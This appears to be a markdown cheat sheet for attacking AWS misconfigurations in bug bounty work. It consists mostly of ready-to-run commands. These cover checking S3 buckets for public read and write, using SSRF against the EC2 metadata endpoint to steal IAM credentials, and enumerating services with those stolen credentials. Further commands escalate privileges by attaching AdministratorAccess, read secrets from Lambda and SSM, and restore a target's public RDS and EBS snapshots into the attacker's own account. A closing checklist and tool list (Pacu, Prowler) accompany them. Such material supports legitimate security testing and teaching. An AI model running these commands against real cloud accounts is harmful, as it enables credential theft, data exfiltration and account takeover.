# ☁️ AWS Misconfiguration Testing

## Overview

AWS is the most common cloud platform in bug bounty targets. Misconfigurations in IAM, S3, Lambda, EC2, and other services frequently lead to data exposure and full account compromise.

---

## S3 Bucket Misconfigurations

```bash
# Check public read access
aws s3 ls s3://BUCKET_NAME --no-sign-request

# Download public files
aws s3 sync s3://BUCKET_NAME . --no-sign-request

# Check write access (try creating a file)
echo "test" | aws s3 cp - s3://BUCKET_NAME/test.txt --no-sign-request

# List bucket ACL
aws s3api get-bucket-acl --bucket BUCKET_NAME --no-sign-request

# Check bucket policy
aws s3api get-bucket-policy --bucket BUCKET_NAME --no-sign-request
```

---

## EC2 Instance Metadata (SSRF → Credentials)

```bash
# Via SSRF vulnerability
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME

# curl if on the instance
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/ec2-role-name

# Response:
{
  "AccessKeyId": "ASIA...",
  "SecretAccessKey": "...",
  "Token": "...",
  "Expiration": "..."
}
```

---

## Using Stolen AWS Credentials

```bash
# Configure
export AWS_ACCESS_KEY_ID=AKIA...
export AWS_SECRET_ACCESS_KEY=...
export AWS_SESSION_TOKEN=...   # if temporary creds

# Who am I?
aws sts get-caller-identity

# What can I do?
aws iam list-attached-user-policies --user-name USERNAME
aws iam get-user-policy --user-name USERNAME --policy-name POLICY

# Enumerate services
aws s3 ls                         # S3 buckets
aws ec2 describe-instances        # EC2 instances
aws rds describe-db-instances     # RDS databases
aws lambda list-functions         # Lambda functions
aws iam list-users                # IAM users
aws iam list-roles                # IAM roles
aws secretsmanager list-secrets   # Secrets Manager
aws ssm get-parameters-by-path --path "/" --recursive  # SSM Parameter Store
```

---

## IAM Privilege Escalation

```bash
# Common escalation paths:
# 1. iam:CreatePolicyVersion → create policy with full access
aws iam create-policy-version --policy-arn ARN --policy-document file://admin.json --set-as-default

# 2. iam:AttachUserPolicy → attach admin policy to own user
aws iam attach-user-policy --user-name ATTACKER --policy-arn arn:aws:iam::aws:policy/AdministratorAccess

# 3. iam:PassRole + lambda:CreateFunction → create Lambda with admin role
aws lambda create-function --function-name evil --role ADMIN_ROLE_ARN ...

# Tool: Pacu (AWS exploitation framework)
python3 pacu.py
```

---

## EBS Snapshot Exposure

```bash
# Public EBS snapshots containing sensitive data
aws ec2 describe-snapshots --owner-ids self --query "Snapshots[?State=='completed']"
aws ec2 describe-snapshots --filters Name=snapshot-id,Values=snap-XXXXX

# Create volume from public snapshot and attach to your EC2
aws ec2 create-volume --snapshot-id snap-XXXXX --availability-zone us-east-1a
```

---

## Lambda Exploitation

```bash
# List Lambda functions
aws lambda list-functions

# Get function details (may have env vars with secrets)
aws lambda get-function-configuration --function-name FUNCTION_NAME

# Invoke function
aws lambda invoke --function-name FUNCTION_NAME --payload '{"test":"test"}' output.txt

# Check environment variables for secrets
aws lambda get-function-configuration --function-name FUNCTION_NAME \
  --query 'Environment.Variables'
```

---

## RDS Public Snapshot

```bash
# Check for public RDS snapshots
aws rds describe-db-snapshots --snapshot-type public --region us-east-1

# Restore to your own account
aws rds restore-db-instance-from-db-snapshot \
  --db-instance-identifier newdb \
  --db-snapshot-identifier arn:aws:rds:us-east-1:TARGET_ACCOUNT:snapshot:SNAP_NAME
```

---

## Checklist

- [ ] Enumerate S3 buckets using naming patterns
- [ ] Test S3 for public read/write access
- [ ] If SSRF exists, hit EC2 metadata endpoint for IAM creds
- [ ] Enumerate IAM permissions with stolen credentials
- [ ] Look for privilege escalation paths
- [ ] Check Lambda environment variables for secrets
- [ ] Check SSM Parameter Store with current credentials
- [ ] Look for public EBS/RDS snapshots
- [ ] Check Secrets Manager access

---

## Tools

```bash
# Pacu – AWS exploitation framework
pip install pacu
pacu

# Prowler – AWS security assessment
pip install prowler
prowler aws

# ScoutSuite – multi-cloud security audit
pip install scoutsuite
scout aws

# enumerate-iam – enumerate permission of IAM creds
python3 enumerate-iam.py --access-key AKIA... --secret-key ...
```

---

## References

- [HackTricks - AWS Pentesting](https://book.hacktricks.xyz/pentesting-cloud/aws-security)
- [Pacu](https://github.com/RhinoSecurityLabs/pacu)
- [flaws.cloud](http://flaws.cloud/) – AWS challenge lab
- [flaws2.cloud](http://flaws2.cloud/) – AWS attacker/defender paths
- [PayloadsAllTheThings - AWS](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Cloud%20-%20AWS%20Pentest.md)
